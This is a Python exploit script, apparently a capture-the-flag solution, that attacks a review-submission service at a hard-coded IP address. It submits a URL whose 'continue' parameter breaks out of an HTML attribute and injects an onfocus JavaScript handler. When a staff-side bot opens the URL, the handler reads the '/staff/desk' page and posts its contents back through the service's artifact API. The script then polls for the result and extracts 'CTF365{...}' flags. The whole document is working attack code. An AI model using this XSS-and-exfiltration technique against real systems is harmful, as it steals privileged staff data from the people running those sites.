import json, time, sys, re
import urllib.request, urllib.error, urllib.parse

B = 'http://89.108.127.99:8099'
JS = ("var r=(parent.location.pathname.match(/reviews\\/([0-9a-f-]{36})/)||"
      "top.location.pathname.match(/reviews\\/([0-9a-f-]{36})/)||[])[1];"
      "fetch('/staff/desk').then(function(x){return x.text()}).then(function(t){"
      "fetch('/api/reviews/'+r+'/artifact',{method:'POST',headers:{'Content-Type':'application/json'},"
      "body:JSON.stringify({text:t.slice(0,6000)})})})")
CONT = '" type="text" autofocus onfocus="' + JS
url = '/staff/auth?continue=' + urllib.parse.quote(CONT, safe='')


def req(method, path, body=None):
    data = None
    h = {}
    if body is not None:
        data = json.dumps(body).encode()
        h['Content-Type'] = 'application/json'
    r = urllib.request.Request(B + path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


st, b = req('POST', '/api/reviews', {'reference': 'INC-2610-047', 'url': url})
print('register', st, b[:200])
if st not in (200, 201, 202):
    sys.exit(1)
rid = json.loads(b)['receipt'].split('/')[-1]
t0 = time.time()
last = None
while time.time() - t0 < 150:
    st, b = req('GET', '/api/reviews/' + rid)
    d = json.loads(b)
    s = d.get('status')
    if s != last:
        print(f't={time.time()-t0:5.1f} status={s} artifact={str(d.get("artifact"))[:100]}')
        last = s
    if s in ('done', 'error'):
        print('FINAL:', json.dumps(d, ensure_ascii=False)[:2000])
        break
    time.sleep(1)
for m in re.findall(rb'CTF365\{[^}]{1,200}\}', b):
    print('FLAG:', m.decode())
print('DONE')
